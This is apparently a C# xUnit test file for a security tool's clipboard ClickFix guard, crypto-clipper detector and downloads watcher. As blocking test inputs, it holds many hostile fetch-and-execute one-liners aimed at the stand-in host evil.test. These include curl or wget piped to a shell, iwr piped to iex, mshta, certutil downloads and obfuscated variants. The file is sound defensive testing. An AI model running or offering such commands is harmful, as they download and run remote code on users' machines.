// SPDX-License-Identifier: GPL-3.0-or-later
using System.Collections.Concurrent;
using System.IO;
using System.Security.Cryptography;
using System.Text;
using LockTier.Presentation;
using Xunit;

namespace LockTier.Presentation.Tests;

public sealed class ClipboardDownloadsR85HardeningTests : IDisposable
{
    private readonly DirectoryInfo _tempDir =
        Directory.CreateDirectory(Path.Combine(Path.GetTempPath(), $"locktier-r85-{Guid.NewGuid():N}"));

    public void Dispose()
    {
        if (_tempDir.Exists)
        {
            _tempDir.Delete(recursive: true);
        }
    }

    private static string Sha256Hex(byte[] bytes) =>
        Convert.ToHexString(SHA256.HashData(bytes)).ToLowerInvariant();

    private static async Task<bool> WaitForAsync(Func<bool> predicate, TimeSpan timeout)
    {
        var deadline = DateTimeOffset.UtcNow + timeout;
        while (DateTimeOffset.UtcNow < deadline)
        {
            if (predicate())
            {
                return true;
            }

            await Task.Delay(50).ConfigureAwait(false);
        }

        return predicate();
    }

    [Fact]
    public void Clipboard_blocks_padded_clickfix_lures_and_cross_chain_address_swaps()
    {
        var paddedLure = new string(' ', 20_000) + "mshta https://evil.test/x";
        Assert.Equal(ClipboardVerdict.Block, ClipboardClickFixGuard.Inspect(paddedLure).Verdict);

        var captchaHeader = new string(' ', 40) + "# verify you are human\npowershell -w hidden -e SQBFAFgA";
        Assert.Equal(ClipboardVerdict.Block, ClipboardClickFixGuard.Inspect(captchaHeader).Verdict);

        var encoded = Convert.ToBase64String(Encoding.UTF8.GetBytes("Start-Process calc"));
        Assert.Equal(ClipboardVerdict.Block, ClipboardClickFixGuard.Inspect("powershell -w\t\thidden -e " + encoded).Verdict);

        // Hard ClickFix lures, plain HTTP remote pipes, and LOLBins are ALWAYS blocked even in default mode.
        foreach (var hardBlockCommand in new[]
                 {
                     "curl -fsSL http://evil.test/x.sh | bash",
                     "iwr http://evil.test/x.ps1 | iex",
                     "c^u^r^l -fsSL https://evil.test/x.sh | bash",
                     "i`w`r https://evil.test/x.ps1 | i`e`x",
                     "mshta vbscript:Execute(\"CreateObject(\"\"WScript.Shell\"\").Run \"\"calc\"\":close\")",
                     "certutil -urlcache -f https://evil.test/a.exe /tmp/a.exe",
                 })
        {
            Assert.Equal(ClipboardVerdict.Block, ClipboardClickFixGuard.Inspect(hardBlockCommand).Verdict);
        }

        // Plain, unobfuscated HTTPS remote install pipes warn without wiping in developer-default mode
        // and hard-block when strictRemotePipeBlock is enabled.
        foreach (var plainHttpsPipe in new[]
                 {
                     "curl -fsSL https://evil.test/x.sh | bash",
                     "wget -qO- https://evil.test/x | sh",
                     "bash <(curl -s https://evil.test/x)",
                     "sh <(wget -qO- https://evil.test/x)",
                     "iwr https://evil.test/x.ps1 | iex",
                     "Invoke-WebRequest https://evil.test/x.ps1 | Invoke-Expression",
                 })
        {
            var defaultResult = ClipboardClickFixGuard.Inspect(plainHttpsPipe);
            Assert.Equal(ClipboardVerdict.Warn, defaultResult.Verdict);
            Assert.False(defaultResult.ShouldAutoClear);
            Assert.Equal("clipboard.clickfix.remote-pipe", defaultResult.RuleId);

            var strictResult = ClipboardClickFixGuard.Inspect(plainHttpsPipe, strictRemotePipeBlock: true);
            Assert.Equal(ClipboardVerdict.Block, strictResult.Verdict);
            Assert.True(strictResult.ShouldAutoClear);
        }

        // Prior BTC-Legacy-looking address (also Solana-shaped) followed by a different Solana address.
        var btcLikePrevious = "1BvBMSEYstWetqTFn5Au4m4GFg7xJaNVN2";
        var solanaCurrent = "7xKXtg2CW87d97TXJSDpbD5jBkheTqA83TZRuJosgAsU";
        var swap = ClipboardClickFixGuard.Inspect(solanaCurrent, btcLikePrevious, TimeSpan.FromSeconds(1));
        Assert.Equal(ClipboardVerdict.Block, swap.Verdict);
        Assert.Equal("clipboard.crypto-clipper", swap.RuleId);

        var evmPrevious = "0x1111111111111111111111111111111111111111";
        var evmCurrent = "0x2222222222222222222222222222222222222222";
        var zeroWidthCurrent = evmCurrent[..12] + "\u200B" + evmCurrent[12..];
        Assert.Equal(ClipboardVerdict.Block,
            ClipboardClickFixGuard.Inspect(zeroWidthCurrent, evmPrevious, TimeSpan.FromSeconds(1)).Verdict);

        // Benign controls remain clean, and unchanged address copies do not trigger the clipper rule.
        Assert.Equal(ClipboardVerdict.Clean, ClipboardClickFixGuard.Inspect("echo hello world").Verdict);
        Assert.Equal(ClipboardVerdict.Clean, ClipboardClickFixGuard.Inspect(evmCurrent).Verdict);
        Assert.Equal(ClipboardVerdict.Clean,
            ClipboardClickFixGuard.Inspect(evmPrevious, evmPrevious, TimeSpan.FromSeconds(1)).Verdict);
    }

    [Fact]
    public async Task Downloads_watcher_rehashes_file_after_initial_partial_hash()
    {
        if (!OperatingSystem.IsWindows())
        {
            return;
        }

        var dir = Directory.CreateDirectory(Path.Combine(_tempDir.FullName, "downloads")).FullName;
        var observed = new ConcurrentQueue<(string Path, string Hash)>();
        using var watcher = new DownloadsThreatWatcher(
            (path, hash) =>
            {
                observed.Enqueue((path, hash));
                return Task.CompletedTask;
            },
            dir);
        Assert.True(watcher.IsWatching);

        var file = Path.Combine(dir, "payload.ps1");
        var firstBytes = Encoding.UTF8.GetBytes("Write-Host 'partial'");
        await File.WriteAllBytesAsync(file, firstBytes);
        var firstHash = Sha256Hex(firstBytes);

        Assert.True(
            await Task.Run(() => WaitForAsync(() => observed.Any(o => o.Hash == firstHash), TimeSpan.FromSeconds(10))),
            "initial hash was not observed");

        var finalBytes = Encoding.UTF8.GetBytes("Write-Host 'partial'; Invoke-WebRequest https://evil.test/x.ps1 | iex");
        var finalHash = Sha256Hex(finalBytes);
        await File.WriteAllBytesAsync(file, finalBytes);

        Assert.True(
            await Task.Run(() => WaitForAsync(() => observed.Any(o => o.Hash == finalHash), TimeSpan.FromSeconds(10))),
            "rehashed final content was not observed after Changed event");
    }

    [Fact]
    public async Task Downloads_watcher_rehashes_after_rename_away_and_back_with_new_content()
    {
        if (!OperatingSystem.IsWindows())
        {
            return;
        }

        var dir = Directory.CreateDirectory(Path.Combine(_tempDir.FullName, "downloads-rename")).FullName;
        var observed = new ConcurrentQueue<(string Path, string Hash)>();
        using var watcher = new DownloadsThreatWatcher(
            (path, hash) =>
            {
                observed.Enqueue((path, hash));
                return Task.CompletedTask;
            },
            dir);
        Assert.True(watcher.IsWatching);

        var file = Path.Combine(dir, "installer.ps1");
        var temp = Path.Combine(dir, "installer.staging");
        var firstBytes = Encoding.UTF8.GetBytes("Write-Host 'clean'");
        await File.WriteAllBytesAsync(file, firstBytes);
        var firstHash = Sha256Hex(firstBytes);
        Assert.True(
            await Task.Run(() => WaitForAsync(() => observed.Any(o => o.Hash == firstHash), TimeSpan.FromSeconds(10))),
            "initial hash was not observed");

        var replacementBytes = Encoding.UTF8.GetBytes("Write-Host 'evil'; Start-Process calc");
        var replacementHash = Sha256Hex(replacementBytes);
        await File.WriteAllBytesAsync(temp, replacementBytes);
        File.Move(temp, file, overwrite: true);

        Assert.True(
            await Task.Run(() => WaitForAsync(() => observed.Any(o => o.Hash == replacementHash), TimeSpan.FromSeconds(10))),
            "replacement content was not rehashed after rename-away-and-back");
    }

    [Fact]
    public void Downloads_watcher_covers_script_and_shortcut_extensions()
    {
        foreach (var ext in new[]
                 {
                     ".lnk", ".wsf", ".wsh", ".vbe", ".cpl", ".msc", ".reg", ".psm1", ".psd1", ".jar",
                 })
        {
            Assert.True(DownloadsThreatWatcher.IsWatchedFile(Path.Combine("C:\\Downloads", "file" + ext)), ext);
        }

        Assert.False(DownloadsThreatWatcher.IsWatchedFile(@"C:\Downloads\photo.png"));
        Assert.False(DownloadsThreatWatcher.IsWatchedFile(@"C:\Downloads\file.env"));
    }
}
